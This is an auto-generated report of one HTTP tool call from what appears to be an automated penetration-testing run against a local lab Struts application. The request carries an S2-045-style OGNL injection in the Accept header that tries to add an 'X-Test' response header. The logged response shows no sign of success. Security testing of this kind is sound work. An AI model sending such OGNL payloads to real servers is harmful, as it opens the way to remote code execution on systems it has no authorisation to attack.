# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: s2_045_double_encoding_and_acc
- **Call ID**: 3IiPbxprEHi8yGWvjn2sZLFsd2b

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: "no"
keyword: X-Test
method: POST
packet: |-
    POST /sendMessageAction.action HTTP/1.1
    Host: 127.0.0.1:32806
    Content-Type: application/x-www-form-urlencoded
    Accept: %{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('X-Test','ognl_hit')}

    message=test
redirect-times: 3
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32806/sendMessageAction.action (https=false)
[info] request packet (257 bytes):
POST /sendMessageAction.action HTTP/1.1
Host: 127.0.0.1:32806
Content-Type: application/x-www-form-urlencoded
Accept: %{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('X-Test','ognl_hit')}
Content-Length: 12

message=test
[info] remote 127.0.0.1:32806 is open
[info] dns: 102ns, connect: 269.284µs, server: 8.54745ms, total: 9.89898ms
[info] response: HTTP/1.1 200 (body size: 1040)
[info] request packet [size:257] saved to /home/djx/yakit-projects/temp/http-request-1490168562.txt
[info] response packet [size:1257] saved to /home/djx/yakit-projects/temp/http-response-3344915252.txt
[info] response packet (1257 bytes):
HTTP/1.1 200
Set-Cookie: JSESSIONID=672D7F09A3E1627D8E700F21BF4FC4C5; Path=/; HttpOnly
Content-Type: text/html; charset=ISO-8859-1
Content-Language: en
Date: Thu, 03 Dec 2026 06:34:50 GMT
Content-Length: 1040


<!DOCTYPE html>
<html>
<head>
    <title>Success</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            background-color: #f4f4f4;
            margin: 0;
            padding: 0;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
        }
        .container {
            background-color: white;
            padding: 20px;
            border-radius: 10px;
            box-shadow: 0 0 10px rgba(0, 0, 0, 0.1);
            width: 400px;
        }
        h1 {
            color: #333;
            text-align: center;
        }
        h2 {
            color: #555;
        }
        p {
            color: #666;
            background-color: #e9ecef;
            padding: 10px;
            border-radius: 5px;
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>Message registered successfully.</h1>
        
            <h2>Your message:</h2>
            <p>test</p>
        
    </div>
</body>
</html>


[info] searching keyword pattern: X-Test
``````````

## STDERR

(empty)
